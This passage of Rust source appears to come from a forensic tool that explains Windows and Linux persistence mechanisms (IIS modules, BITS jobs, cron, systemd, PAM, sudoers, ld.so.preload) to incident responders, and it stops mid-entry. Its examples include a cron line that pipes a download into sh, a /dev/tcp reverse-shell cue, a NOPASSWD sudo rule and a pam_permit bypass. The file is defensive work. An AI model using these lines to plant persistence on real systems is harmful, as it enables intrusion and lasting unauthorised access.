            r"`sc failure <service> command= <command> actions= run/0`, on a service that exists.",
            "When that service stops unexpectedly, as SYSTEM. An attacker who can crash the service decides when.",
            "Any `FailureCommand`: almost no software sets one.",
        ),
        T::SafeBootAlternateShell => l(
            "Shell of Safe Mode with Command Prompt",
            "T1547",
            "When Windows starts in Safe Mode with Command Prompt it runs the program named in one registry value in place of the desktop.",
            r"HKLM\System\CurrentControlSet\Control\SafeBoot, value `AlternateShell` (stock: `cmd.exe`).",
            "The value changed to another program; some malware also forces the next boot into Safe Mode, where security products do not start.",
            "At logon in that mode of Safe Mode, as the user.",
            "Anything other than `cmd.exe`.",
        ),
        T::BrowserExtensions => l(
            "Browser extension",
            "T1176",
            "An extension is code the browser runs inside itself: it can read and change the pages the user visits. It can be installed by the user from the store, forced by a policy, or loaded from a folder.",
            r"The profile of each browser (`Preferences`, `Secure Preferences` and the `Extensions` folder in Chromium browsers, `extensions.json` in Firefox), and the policy keys under Software\Policies (`ExtensionInstallForcelist`).",
            "An extension installed from the store, sideloaded from a folder (\"unpacked\"), or force-installed with a policy value so the user cannot remove it.",
            "Each time the browser starts, inside it, as the user, with access to whatever its permissions name.",
            "Where it came from (not the store, or forced by a policy the organisation does not have), when it was installed, and permissions over every site, cookies or web requests.",
        ),
        T::ApplicationShims => l(
            "Application shim database",
            "T1546.011",
            "Shims are how Windows keeps old programs working: small fixes applied to a program as it starts, described in a database. A fix can be \"load this DLL\" or \"start this other program\".",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\InstalledSDB and `Custom\<program.exe>`; the `.sdb` files are in C:\Windows\AppPatch\Custom.",
            "A custom `.sdb` built with the Compatibility Toolkit and installed with `sdbinst.exe`, for a program that is started often.",
            "Each time that program starts, inside it, with its rights.",
            "Custom databases are rare outside companies that maintain legacy software. Which program each is applied to, and what the fix does.",
        ),
        T::PrintProcessors => l(
            "Print processor",
            "T1547.012",
            "A print processor is a DLL the spooler uses to turn a print job into what the printer understands.",
            r"HKLM\System\CurrentControlSet\Control\Print\Environments\<environment>\Print Processors\<name>, value `Driver`; the DLL is in the spooler's `prtprocs` folder.",
            "A new key with a `Driver` naming a DLL copied into that folder.",
            "At boot, when the spooler starts, inside `spoolsv.exe`: as SYSTEM.",
            "A processor other than `winprint` that no installed printer driver accounts for.",
        ),
        T::TelemetryController => l(
            "Telemetry controller command",
            "T1053.005",
            "The compatibility telemetry of Windows runs daily from a scheduled task, and runs in turn the commands it finds on a list in the registry.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\TelemetryController\<name>, value `Command`.",
            "A new sub-key with a `Command` and the values that say when it applies.",
            "When the Microsoft Compatibility Appraiser task runs (daily, and when started by hand), launched by `CompatTelRunner.exe` as SYSTEM.",
            "A command that is not one of Windows' own in System32.",
        ),
        T::WinlogonExtras => l(
            "Other programs Winlogon starts",
            "T1547.004",
            "Besides `Userinit` and `Shell`, Winlogon reads a handful of old values that name a program or a DLL: a task manager, a setup program, the DLL of the logon dialog of Windows XP.",
            r"HKLM and HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon, values `Taskman`, `AppSetup`, `VMApplet`, `GinaDLL`, `System`, `UIHost`.",
            "The path of a program written in one of them.",
            "At logon, by Winlogon or by `userinit.exe`; several of them only on old versions of Windows.",
            "Any of these values with content, other than the stock `VMApplet` (`SystemPropertiesPerformance.exe /pagefile`).",
        ),
        T::ServerPluginDlls => l(
            "Plugin DLL of a server role",
            "T1547.008, T1574",
            "Some server roles load a DLL named in the registry: the DNS server has a plugin for name resolution, and on a domain controller `lsass.exe` loads extensions of the directory service.",
            r"HKLM\System\CurrentControlSet\Services\DNS\Parameters, value `ServerLevelPluginDll`; Services\NTDS, values `DirectoryServiceExtPt` and `LsaDbExtPt`; Control\LsaExtensionConfig\LsaSrv, value `Extensions`.",
            r"`dnscmd /config /serverlevelplugindll \\host\share\x.dll`, which a member of DnsAdmins can run remotely, or the value written directly.",
            "When the service starts: the DNS server as SYSTEM, the directory extensions inside `lsass.exe` on a domain controller.",
            "Any `ServerLevelPluginDll` at all, a DLL on a network share, and an extension that is not Windows' own.",
        ),
        T::AutodialDll => l(
            "Winsock autodial DLL",
            "T1574",
            "Winsock, the network library every program uses, loads a helper DLL for dial-up connections. Its name is a registry value.",
            r"HKLM\System\CurrentControlSet\Services\WinSock2\Parameters, value `AutodialDLL` (stock: `rasadhlp.dll` in System32).",
            "The value pointed at another DLL.",
            "Inside every program that opens a network connection, with the rights of each.",
            r"Any path other than `%SystemRoot%\System32\rasadhlp.dll`.",
        ),
        T::AmsiProviders => l(
            "AMSI provider",
            "T1546",
            "The Antimalware Scan Interface hands scripts and macros to the antivirus before they run. Each antivirus registers a provider: a DLL loaded into every program that uses the interface.",
            r"HKLM\Software\Microsoft\AMSI\Providers\{CLSID}, the component registered under Software\Classes\CLSID.",
            "A new CLSID key, with the component registered to a DLL.",
            "Each time PowerShell, a script host or an Office program with macros starts, inside it, with its rights.",
            "A provider that is not the installed antivirus's.",
        ),
        T::OfficeTest => l(
            "Office Test DLL",
            "T1137.002",
            "A registry key left for Microsoft's own performance tests of Office: when it names a DLL, every Office program loads it as it starts.",
            r"HKCU or HKLM\Software\Microsoft\Office test\Special\Perf, default value.",
            "The key created, with the path of a DLL as its default value. Under HKCU it needs no administrator rights.",
            "Each time Word, Excel, Outlook or another Office program starts, inside it, as the user.",
            "The key does not exist on any normal installation of Office. Its presence is the finding.",
        ),
        T::OutlookPersistence => l(
            "Outlook home page or macro",
            "T1137.004, T1137",
            "A folder of Outlook can show a web page in place of its messages, and that page can run script with access to Outlook. Outlook can also be told to load its macro project at start.",
            r"HKCU\Software\Microsoft\Office\<version>\Outlook\WebView\<folder>, value `URL`; `Today`, value `UserDefinedUrl`; `Security`, value `LoadMacroProviderOnBoot`; the macros are in `VbaProject.OTM`.",
            "A URL set as the home page of the Inbox (it can be done from the mailbox, remotely, with stolen credentials), or macros added to the project with their loading forced.",
            "Each time Outlook opens that folder, or starts, as the user.",
            "Any home page URL on a mail folder, and `LoadMacroProviderOnBoot` set to 1.",
        ),
        T::BootVerificationProgram => l(
            "Boot verification program",
            "T1547",
            "Windows lets a program decide whether a boot was good, so the configuration can be kept as \"last known good\". The Service Control Manager starts it at boot.",
            r"HKLM\System\CurrentControlSet\Control\BootVerificationProgram, value `ImagePath`; and Control, value `ServiceControlManagerExtension`.",
            "The path of a program in `ImagePath`.",
            "At every boot, started by the Service Control Manager, as SYSTEM.",
            r"Any `ImagePath`, and an extension other than `%SystemRoot%\System32\scext.dll`.",
        ),
        T::DotNetDebugger => l(
            "Debugger of .NET programs",
            "T1546",
            "When a .NET program fails with an error nobody handles, the runtime can start a debugger named in the registry.",
            r"HKLM\Software\Microsoft\.NETFramework, value `DbgManagedDebugger` (and the Wow6432Node copy).",
            "A command line in that value.",
            "Each time a .NET program crashes, with the rights of that program.",
            "On a machine without Visual Studio the value is absent. Anything that is not `vsjitdebugger.exe` is to be explained.",
        ),
        T::AccessibilityTools => l(
            "Accessibility tool",
            "T1546.008",
            "The accessibility tools (on-screen keyboard, magnifier, narrator) can be started from the logon screen, before anybody logs on. The registry says which program each of them is.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs\<name>, value `StartExe`.",
            "The `StartExe` of a tool changed, or a new tool registered, pointing at a program such as `cmd.exe`.",
            "When the tool is started from the logon screen (Win+U, or five times Shift for sticky keys): as SYSTEM, with no password asked. It gives a console to whoever reaches the logon screen, by Remote Desktop too.",
            "A `StartExe` that is not the tool itself in System32 (`osk.exe`, `magnify.exe`, `narrator.exe`…).",
        ),
        T::WinsockProviders => l(
            "Winsock provider",
            "T1546",
            "Winsock can be extended with providers that sit between programs and the network: layered service providers and namespace providers. Each is a DLL loaded into every program that uses the network.",
            r"HKLM\System\CurrentControlSet\Services\WinSock2\Parameters\Protocol_Catalog9 and `NameSpace_Catalog5`.",
            "A provider installed with the Winsock functions made for it, naming a DLL.",
            "Inside every program that opens a network connection, with the rights of each, where it can read and change the traffic.",
            "A provider whose DLL is not one of Windows' in System32 (`mswsock.dll`, `napinsp.dll`, `pnrpnsp.dll`, `wshbth.dll`…) or of an installed network product.",
        ),
        T::CodecDrivers => l(
            "Codec or media driver",
            "T1546",
            "To play sound and video Windows loads codecs: DLLs named on a list in the registry, by kind (`wave`, `midi`, `msacm.*`, `vidc.*`).",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Drivers32 (and the Wow6432Node copy).",
            "A value of one of those kinds with the name of a DLL.",
            "Inside any program that plays or handles sound or video, with its rights.",
            "A codec a stock Windows does not have, or has in another folder, and that no installed media software accounts for.",
        ),
        T::FontDrivers => l(
            "Font driver",
            "T1547",
            "The graphics part of Windows loads font drivers named in the registry to draw kinds of fonts it does not know by itself.",
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Font Drivers.",
            "A value naming a driver file.",
            "At boot, loaded by the graphics subsystem: in the kernel on older versions of Windows.",
            "Anything other than the Adobe Type Manager driver (`atmfd.dll`).",
        ),
        T::PerformanceCounterDlls => l(
            "Performance counter DLL",
            "T1546",
            "A service can publish performance counters through a DLL of its own. Whoever reads the counters loads that DLL and calls the function it names.",
            r"HKLM\System\CurrentControlSet\Services\<name>\Performance, values `Library`, `Open`, `Collect` and `Close`.",
            "A `Performance` key on a service, with the path of a DLL and the name of its opening function.",
            "When something reads the performance counters (Performance Monitor, a monitoring agent, the WMI performance adapter), inside that reader: often as SYSTEM.",
            "A `Library` outside the Windows folder that no installed product accounts for.",
        ),
        T::MsdtcLibraries => l(
            "Oracle libraries of MSDTC",
            "T1574.001",
            "The Distributed Transaction Coordinator loads three Oracle client libraries by name when it starts. Where Oracle is not installed the files do not exist, and Windows looks for them along the search path.",
            r"HKLM\Software\Microsoft\MSDTC\MTxOCI, values `OracleOciLib` (stock: `oci.dll`), `OracleSqlLib` and `OracleXaLib`.",
            "A DLL with one of those names dropped where the service will find it (System32), or the value changed to another name or a full path.",
            "When the MSDTC service starts (on demand, or at boot where it is automatic), inside it, as NetworkService.",
            "A value that is not the stock name, or that gives a folder; and an `oci.dll` in System32 on a machine with no Oracle client.",
        ),
        T::DiskCleanupHandlers => l(
            "Disk Cleanup handler",
            "T1546",
            "Disk Cleanup asks a list of handlers what can be deleted: each is a COM component, and some carry a command to run before or after cleaning.",
            r"HKLM\Software\Microsoft\Windows\CurrentVersion\Explorer\VolumeCaches\<name>: its CLSID, and the values `PreCleanupString` and `CleanupString`.",
            "A new handler key with a CLSID registered to a DLL, or with one of the two commands.",
            "When Disk Cleanup runs: by hand, or from the SilentCleanup scheduled task, which runs with the highest rights of the user.",
            "A handler whose DLL is outside the Windows folder, and any handler that has a command.",
        ),
        T::IisModules => l(
            "IIS module",
            "T1505.004",
            "IIS, the web server of Windows, is built out of modules: each handles one part of a request (authentication, compression, logging). A native module is a DLL; a managed module is a .NET class. IIS loads them into every worker process (`w3wp.exe`), and a module sees every request and every response of the sites it serves.",
            r"C:\Windows\System32\inetsrv\config\applicationHost.config: a native module is an `<add name image>` line under `globalModules` (stock: `%windir%\System32\inetsrv\cachuri.dll`), a managed one an `<add name type>` line under `modules`. A site can add managed modules of its own in the `web.config` of its folder (C:\inetpub\wwwroot\web.config). IIS keeps a copy of applicationHost.config each time it changes, in C:\inetpub\history\CFGHISTORY_<number>.",
            r"`appcmd install module /name:X /image:C:\ProgramData\x.dll`, the IIS Manager, or the file edited by hand. It needs administrator rights on the server.",
            "Each time a worker process starts, which is at the first request to a site after a start or a recycle. The code runs inside `w3wp.exe` as the identity of the application pool, and answers requests from the network: a planted module is a backdoor that needs no file in the web root and no process of its own.",
            r"A native module whose DLL is outside `System32\inetsrv` and the .NET Framework folders (`C:\ProgramData`, `C:\Windows\Temp`, a profile), or is unsigned; a managed type that is not `System.Web.*`. The date of the row is the time of the first copy of the history that has the module, which is when it was added; a module of a `web.config` is dated by that file. A row with no date was already in the oldest copy that is kept, or the server keeps no history: it was there before anything that can date it. Compare the date with the logs of the web server (C:\inetpub\logs\LogFiles): a module added minutes after a strange request was put there by it.",
        ),
        T::IisHandlers => l(
            "IIS handler",
            "T1505.004",
            "IIS decides what answers a request by its path: a list of handlers, each with a pattern (`*.aspx`, `trace.axd`) and what runs for it. A managed handler is a .NET class; a CGI, FastCGI or ISAPI handler names a program or a library (`scriptProcessor`). A module runs for every request; a handler runs only for the requests its pattern matches.",
            r"C:\Windows\System32\inetsrv\config\applicationHost.config: the `<add name path verb type>` and `<add name path verb modules scriptProcessor>` lines under `handlers`. A site adds its own in the `web.config` of its folder (C:\inetpub\wwwroot\web.config), under `handlers` or, for the classic pipeline, `httpHandlers`.",
            r"`appcmd set config /section:handlers /+[name='x',path='*.png',verb='*',type='...']`, the IIS Manager (Handler Mappings), or the file edited by hand. For a `web.config`, write access to the folder of the site is enough, and the account of the application pool often has it: no administrator rights are needed.",
            "On each request whose path matches the pattern, inside `w3wp.exe`, as the identity of the application pool. Nothing runs until that request arrives: the attacker asks for the path when they want in.",
            r"A type that is not `System.*` or `Microsoft.*`; a program or a library that is not `aspnet_isapi.dll`; and a pattern that makes a static file run as a page: `*.png` or `*.txt` given to `System.Web.UI.PageHandlerFactory` turns any image the attacker uploads into a web shell. A handler of `applicationHost.config` is dated by the history IIS keeps, one of a `web.config` by the file. Compare the date with the logs of the web server (C:\inetpub\logs\LogFiles).",
        ),
        T::IisMachineKey => l(
            "IIS machine key",
            "T1606",
            "ASP.NET signs and encrypts what it sends to the browser and reads back (the ViewState, the forms authentication cookie) with two keys, the `machineKey`. By default they are generated on the server and are not written in the configuration. Whoever knows the keys can sign a ViewState the server accepts and deserialises, which runs code in the application with no login. This entry runs nothing by itself: it lets somebody in again.",
            r"The `<machineKey validationKey decryptionKey>` line under `system.web`, in the `web.config` of a site (C:\inetpub\wwwroot\web.config) or in `applicationHost.config`. faramir says which of the two keys is written in the file and how long it is, never the key.",
            "The file edited by hand, or the IIS Manager (Machine Key). Server farms write the keys on purpose, so that every server reads the cookies of the others. An attacker writes keys they know, or reads the ones that are there.",
            "Nothing runs at boot or at logon. The keys are used on each request that carries a ViewState or a cookie: a request signed with them is trusted.",
            "A key written in the file on a server that is not part of a farm, and a `web.config` changed during the incident. A key that was only read and copied leaves no change in the file: if the server was compromised while its keys were in the configuration, change them.",
        ),
        T::BitsJobs => l(
            "BITS transfer job",
            "T1197",
            "The Background Intelligent Transfer Service downloads and uploads files in the background, across reboots: Windows Update uses it. A job can name a program to run when the transfer ends.",
            r"The queue of the service: C:\ProgramData\Microsoft\Network\Downloader\qmgr.db (or `qmgr0.dat` and `qmgr1.dat`). Nothing in the registry or the Startup folders.",
            r"`bitsadmin /create`, `/addfile` and `/SetNotifyCmdLine`, or PowerShell's BITS cmdlets. A job that never finishes (a file that does not exist) retries, and runs its command each time, for up to ninety days.",
            "When the job ends or fails, as the user who created it; the download itself is done by the service, so the connection comes from `svchost.exe`.",
            "A job with a notify command, a job that downloads from an address that is not an update service, or into a user or temporary folder.",
        ),
        T::DeletedRegistry => l(
            "Deleted registry persistence",
            "",
            "When a key or a value is deleted from the registry its bytes stay in the hive file until that space is used again. Faramir reads those freed cells and puts back on its path what it finds.",
            "The free space of the registry hives, and their transaction logs.",
            "Nobody sets it: it is what is left when somebody deletes an entry, an attacker cleaning up or an uninstaller.",
            "It does not run any more. It tells what ran, and from which key.",
            "What the deleted entry started, and the date of the key it was in: an entry created and deleted within the incident is cleaning up.",
        ),
    }
}

/// The Linux lessons, by the artifact they explain (what follows `linux:`,
/// without the words that say how the entry was found). A name that ends in
/// `:` stands for every artifact that starts with it.
const LINUX: &[(&str, Lesson)] = &[
    ("cron:user_spool", l(
        "Cron job of a user",
        "T1053.003",
        "cron runs commands on a schedule. Every user can have a table of their own, with a line per job: five fields that say when, and the command.",
        "/var/spool/cron/crontabs/<user> (Debian, Ubuntu) or /var/spool/cron/<user> (Red Hat).",
        "`crontab -e` as that user, or the file written directly: `*/5 * * * * curl -s http://host/x | sh` runs every five minutes; `@reboot` runs at each boot.",
        "At the times its fields say, as the user the table belongs to. Root's table runs as root.",
        "Commands that download and run, that open a connection back (`bash -i >& /dev/tcp/…`), or that run from /tmp, /dev/shm or a hidden folder; `@reboot` lines; and a table for an account that should have none (`www-data`).",
    )),
    ("cron:system_job", l(
        "System cron job",
        "T1053.003",
        "Besides the tables of the users, cron reads the system's: one file for the whole machine and a folder where packages drop theirs. Their lines carry one more field: the user to run as.",
        "/etc/crontab and the files of /etc/cron.d.",
        "A line added to /etc/crontab or a file dropped in /etc/cron.d: `* * * * * root /usr/local/bin/x`.",
        "At the times its fields say, as the user the line names, usually root.",
        "A file in /etc/cron.d that no package owns, lines that run from a writable folder, and the dates of the files.",
    )),
    ("cron:periodic:", l(
        "Periodic cron script",
        "T1053.003",
        "Four folders hold scripts that run every hour, day, week and month: it is how packages schedule their housekeeping (rotating logs, updating databases).",
        "/etc/cron.hourly, /etc/cron.daily, /etc/cron.weekly and /etc/cron.monthly.",
        "An executable script dropped in one of the folders. No schedule to write: the folder is the schedule.",
        "Once per period, as root.",
        "A script no package owns, a name copied from a legitimate one, and what the script does.",
    )),
    ("anacron:job", l(
        "Anacron job",
        "T1053.003",
        "anacron runs jobs that were due while the machine was off: where cron would have missed them, it runs them when the machine is next up.",
        "/etc/anacrontab.",
        "A line with a period in days, a delay in minutes, a name and the command.",
        "Shortly after boot or once a day, as root.",
        "Any line beyond the three that run the cron.daily, cron.weekly and cron.monthly folders.",
    )),
    ("at:job", l(
        "Job queued with at",
        "T1053.002",
        "`at` runs a command once, at a time given. The job waits in a spool as a small shell script.",
        "/var/spool/at or /var/spool/cron/atjobs.",
        "`echo <command> | at now + 1 hour`. A job that queues itself again when it runs repeats for ever.",
        "At its time, once, as the user who queued it.",
        "Any job on a server where nobody uses `at`, and what its script runs.",
    )),
    ("systemd:service", l(
        "systemd service",
        "T1543.002",
        "systemd starts and supervises the services of the machine. Each is described by a unit file: what to run (`ExecStart`), as whom (`User`), whether to restart it, and when to start it (`WantedBy`).",
        "/etc/systemd/system (made on the machine; wins over the rest), /usr/lib/systemd/system or /lib/systemd/system (from packages), and ~/.config/systemd/user for the services of one user.",
        "A `.service` file with an `ExecStart` line, then `systemctl enable --now name`, which links it under `multi-user.target.wants`. `Restart=always` brings it back when it is killed.",
        "At boot once enabled (a user unit, at that user's logon), as root unless the unit names a `User`.",
        "Units in /etc/systemd/system that no package owns; an `ExecStart` that runs a script, an interpreter with inline code, or a file in /tmp, /dev/shm, /var/tmp or a home; names that imitate system services; and the date of the file.",
    )),
    ("systemd:timer", l(
        "systemd timer",
        "T1053.006",
        "A timer is systemd's way of scheduling: a unit that starts a service at a time or at an interval. It does what cron does, and is easier to miss.",
        "A `.timer` file next to the service it starts, in the same folders as services.",
        "A `.timer` with `OnCalendar=` or `OnBootSec=` / `OnUnitActiveSec=`, a `.service` of the same name, and `systemctl enable --now name.timer`.",
        "When the timer says, running the service it names, as that service's user (root by default).",
        "A timer made on the machine (/etc/systemd/system) with a short interval, and above all the service it starts.",
    )),
    ("systemd:socket", l(
        "systemd socket",
        "T1543.002",
        "systemd can listen on a port or a socket on behalf of a service, and start the service only when somebody connects.",
        "A `.socket` file with the service it starts, in the same folders as services.",
        "A `.socket` with a `ListenStream=` port and a service that runs a shell or a program on each connection (`Accept=yes`).",
        "When something connects, as the service's user. Nothing runs, and no process shows, until then.",
        "A socket made on the machine that listens on a network port, and what its service runs.",
    )),
    ("systemd:path", l(
        "systemd path unit",
        "T1543.002",
        "A path unit watches a file or a folder and starts a service when it appears or changes.",
        "A `.path` file with the service it starts, in the same folders as services.",
        "A `.path` with `PathExists=` or `PathChanged=`, and its service.",
        "When the watched path changes, as the service's user.",
        "A path unit made on the machine, what it watches and what its service runs.",
    )),
    ("systemd:generator", l(
        "systemd generator",
        "T1543.002",
        "Generators are programs systemd runs very early in the boot to create units on the fly (from /etc/fstab, for instance). Whatever is in their folders is run.",
        "/etc/systemd/system-generators, /usr/lib/systemd/system-generators and their `user-generators` twins.",
        "An executable dropped in one of the folders.",
        "At every boot and each time systemd reloads its configuration, as root, before any service.",
        "A generator no package owns. The folders under /etc are empty on most systems.",
    )),
    ("sysv:init_script", l(
        "SysV init script",
        "T1037.004",
        "Before systemd, each service was a shell script the system ran at boot with the word `start`. The scripts are still honoured.",
        "/etc/init.d (or /etc/rc.d/init.d), linked from the /etc/rc<N>.d folders of each runlevel.",
        "A script dropped in /etc/init.d and enabled with `update-rc.d` or `chkconfig`.",
        "At boot, as root.",
        "A script no package owns, or a packaged one that has been changed.",
    )),
    ("boot:rc_local", l(
        "The rc.local script",
        "T1037.004",
        "A script kept for the administrator's own commands: the system runs it at the end of the boot.",
        "/etc/rc.local (or /etc/rc.d/rc.local).",
        "A line added to the file, and the file made executable.",
        "At the end of every boot, as root.",
        "Any command in it: on a modern system the file is absent or does nothing.",
    )),
    ("boot:init_override", l(
        "init replaced on the kernel command line",
        "T1542",
        "The kernel starts one program, init, which starts everything else. The boot loader can tell it to start another one in its place.",
        "/etc/default/grub and /boot/grub/grub.cfg: `init=` and `rdinit=` on the kernel command line.",
        "`init=/path/to/program` added to the command line of the kernel.",
        "At every boot, as the first process of the system, as root.",
        "Any `init=` that does not name the system's own init.",
    )),
    ("shell:", l(
        "Shell start-up file",
        "T1546.004",
        "A shell reads a few files each time it starts, to set up the session: variables, aliases, the prompt. Any command in them runs too.",
        "For one user: ~/.bashrc, ~/.bash_profile, ~/.profile, ~/.zshrc. For everybody: /etc/profile, /etc/bash.bashrc and the scripts of /etc/profile.d.",
        "A line added to one of the files, or a script dropped in /etc/profile.d.",
        "Each time that user opens a shell or logs on (by SSH too), as that user. Root's files run as root when an administrator logs on.",
        "Lines that download, that start something in the background, that open a connection, or that set `LD_PRELOAD` or an alias for `sudo` or `ssh`.",
    )),
    ("ssh:authorized_key", l(
        "SSH authorized key",
        "T1098.004",
        "An account accepts SSH logins from whoever holds the private half of a key listed in its `authorized_keys`. No password is asked.",
        "~/.ssh/authorized_keys (and `authorized_keys2`) of each account.",
        "One line appended with the attacker's public key. Options before the key can run a command at each login (`command=\"…\"`).",
        "It runs nothing by itself: it is a door. Whoever holds the key logs on as that account whenever they want, and a password change does not close it.",
        "Keys nobody recognises, a key on an account that should not log on (`root`, a service account), the comment at the end of the line, and `command=` options.",
    )),
    ("ssh:authorized_keys_command", l(
        "AuthorizedKeysCommand of the SSH server",
        "T1098.004",
        "The SSH server can ask a program which keys an account accepts, in place of reading a file. It is meant for keys kept in a directory service.",
        "/etc/ssh/sshd_config and the files of /etc/ssh/sshd_config.d: `AuthorizedKeysCommand` and `AuthorizedKeysCommandUser`.",
        "The directive pointed at a program that prints the attacker's key, or that does something else each time it is called.",
        "At every login attempt, before authentication, as the user the directive names.",
        "Any `AuthorizedKeysCommand` that is not the organisation's own.",
    )),
    ("ssh:force_command", l(
        "ForceCommand of the SSH server",
        "T1546",
        "The SSH server can run a fixed command at every login in place of what the user asked for.",
        "/etc/ssh/sshd_config and /etc/ssh/sshd_config.d: `ForceCommand`, often inside a `Match` block.",
        "A `ForceCommand` that runs a program and then the user's shell, so nothing looks different.",
        "At every SSH login it applies to, as the user who logs on.",
        "Any `ForceCommand` the administrators did not set (restricted SFTP accounts are the usual legitimate use).",
    )),
    ("ssh:rc_script", l(
        "SSH rc script",
        "T1546.004",
        "The SSH server runs a script at each login, before the user's shell.",
        "/etc/ssh/sshrc for everybody, ~/.ssh/rc for one account.",
        "The file created, with the commands to run.",
        "At every SSH login, as the user who logs on.",
        "The files do not exist by default: any content is to be read.",
    )),
    ("sudoers:nopasswd", l(
        "sudo without a password",
        "T1548.003",
        "The sudoers files say who may run what as root. `NOPASSWD` lets a user do it without being asked for a password.",
        "/etc/sudoers and the files of /etc/sudoers.d.",
        "A line such as `user ALL=(ALL) NOPASSWD: ALL`, or a file dropped in /etc/sudoers.d.",
        "It runs nothing by itself: it makes that account root whenever it wants.",
        "A rule for an account that is not an administrator (a service account above all), a file in /etc/sudoers.d no package owns, and rules for programs that give a shell.",
    )),
    ("sudoers:defaults_override", l(
        "sudo defaults changed",
        "T1548.003",
        "`Defaults` lines change how sudo behaves: which variables it keeps, how long a password is remembered, what it logs.",
        "/etc/sudoers and /etc/sudoers.d.",
        "A `Defaults` line that keeps dangerous variables (`env_keep += LD_PRELOAD`), turns authentication off (`!authenticate`), or never forgets the password (`timestamp_timeout=-1`).",
        "It runs nothing by itself: it weakens every later use of sudo.",
        "Any of those settings, and logging turned off.",
    )),
    ("pam:exec_backdoor", l(
        "PAM pam_exec",
        "T1556.003",
        "PAM is the chain of modules every login goes through. `pam_exec` is a module that runs a program as part of the chain, and can hand it the password.",
        "The files of /etc/pam.d (`sshd`, `sudo`, `common-auth`…).",
        "A line such as `auth optional pam_exec.so expose_authtok /path/script` in the stack of a service.",
        "At every authentication through that service, as root, with the password typed when `expose_authtok` is there.",
        "Any `pam_exec` line, and what its program does.",
    )),
    ("pam:permit_bypass", l(
        "PAM pam_permit placed to let everybody in",
        "T1556.003",
        "`pam_permit` is a module that always says yes. Put first in a stack, or with a control that ends the stack, no password is checked.",
        "The files of /etc/pam.d.",
        "`auth sufficient pam_permit.so` at the top of the `auth` stack of a service.",
        "At every authentication through that service: any password is accepted.",
        "`pam_permit` anywhere but at the end of a stack, where distributions put it.",
    )),
    ("pam:custom_module_path", l(
        "PAM module loaded from an unusual path",
        "T1556.003",
        "PAM modules are libraries in one system folder. A line can name a module by its full path, anywhere on the disk.",
        "The files of /etc/pam.d; the modules themselves are in /lib/security or /usr/lib/<arch>/security.",
        "A line that loads a module from /tmp, /opt, a home, or a module with a new name copied into the system folder.",
        "At every authentication through that service, as root, with the password within reach.",
        "A module outside the system folder, or one no package owns.",
    )),
    ("rootkit:ld_so_preload", l(
        "ld.so.preload",
        "T1574.006",
        "The dynamic linker loads the libraries named in one file into every program that starts, before the program's own. It is how user-mode rootkits hide files, processes and connections.",
        "/etc/ld.so.preload.",
        "The path of a library written in the file.",
        "Inside every dynamically linked program started from then on, with the rights of each: root's included.",
        "The file does not exist on a normal system. Any library named in it is to be taken apart; and the tools of the running system cannot be trusted while it is there.",
    )),
    ("ld:library_path", l(
        "Folder added to the dynamic linker",
        "T1574.006",
        "The linker looks for libraries in a list of folders. A folder added before the system's lets a library of the same name take the place of the real one.",
        "/etc/ld.so.conf and the files of /etc/ld.so.conf.d.",
        "A line with a folder the attacker can write to, holding a library named like one programs load.",
        "Inside every program that loads a library by that name.",
        "A folder that is not the system's or an installed product's, above all one under /tmp, /home or /var.",
    )),
    ("kernel:module_load", l(
        "Kernel module loaded at boot",
        "T1547.006",
        "A kernel module is code that runs inside the kernel: a driver, or a rootkit. The system loads at boot the ones named in a few files.",
        "/etc/modules, /etc/modules-load.d and /usr/lib/modules-load.d; the modules are under /lib/modules/<version>.",
        "The name of a module written in one of those files, and its `.ko` file placed with the others.",
        "At every boot, in the kernel: above root, where it can hide anything from the system itself.",
        "A module the distribution does not ship, or one not signed where the others are.",
    )),
    ("modprobe:install_command", l(
        "modprobe install command",
        "T1547.006",
        "`modprobe` can be told to run a command in place of loading a module: `install <module> <command>`.",
        "The files of /etc/modprobe.d.",
        "An `install` line for a module the system loads by itself, with a command that runs something and then loads the module.",
        "Each time that module is asked for (at boot for most), as root.",
        "`install` lines that run anything but `/bin/true`, `/bin/false` or another `modprobe` (the usual way of disabling a module).",
    )),
    ("udev:run_action", l(
        "udev rule that runs a program",
        "T1546",
        "udev reacts to devices appearing and disappearing. A rule can run a program when a device matches.",
        "/etc/udev/rules.d (made on the machine) and /usr/lib/udev/rules.d or /lib/udev/rules.d (from packages).",
        "A rule with `RUN+=\"/path/program\"`, matching a device that is always there or that appears at every boot.",
        "When a matching device appears: at boot for most, as root.",
        "A rule in /etc/udev/rules.d no package owns, and a `RUN` that starts a shell, a script or a program outside the system folders.",
    )),
    ("xdg:autostart", l(
        "Desktop autostart entry",
        "T1547.013",
        "A graphical desktop starts the programs described by `.desktop` files in its autostart folders: the Linux counterpart of the Startup folder.",
        "~/.config/autostart for one user, /etc/xdg/autostart for everybody.",
        "A `.desktop` file with an `Exec=` line.",
        "At each graphical logon, as that user.",
        "The `Exec` line: a shell with inline commands, a hidden file, a program in the home or in /tmp.",
    )),
    ("x11:session_script", l(
        "X session script",
        "T1546.004",
        "Starting a graphical session runs a chain of scripts, the system's and the user's.",
        "/etc/X11/Xsession.d for everybody; ~/.xprofile, ~/.xsession and ~/.xinitrc for one user.",
        "A script dropped in the folder, or a line added to one of the user's files.",
        "At each graphical logon, as that user.",
        "A script no package owns, and commands that start something in the background.",
    )),
    ("motd:script", l(
        "Message-of-the-day script",
        "T1546",
        "The message shown at login is built by running the scripts of a folder, one after the other.",
        "/etc/update-motd.d.",
        "An executable script dropped in the folder, or a line added to one that is there.",
        "At every login, by SSH or on the console, as root, before the user sees a prompt.",
        "A script no package owns, and any command that does more than print text.",
    )),
    ("network:hook_script", l(
        "Network hook script",
        "T1546",
        "When a network interface goes up or down, or gets an address, the system runs the scripts of a few folders: it is how routes and name servers are updated.",
        "/etc/NetworkManager/dispatcher.d, /etc/network/if-up.d and its siblings, /etc/dhcp/dhclient-exit-hooks.d.",
        "An executable script dropped in one of the folders.",
        "At each network change (at least once per boot), as root.",
        "A script no package owns, and what it does besides configuring the network.",
    )),
    ("logrotate:script", l(
        "logrotate script",
        "T1053",
        "logrotate rotates the logs daily, and each of its configurations can carry shell commands to run before or after (to tell a service to reopen its log).",
        "/etc/logrotate.conf and the files of /etc/logrotate.d: the `prerotate`, `postrotate`, `firstaction` and `lastaction` blocks.",
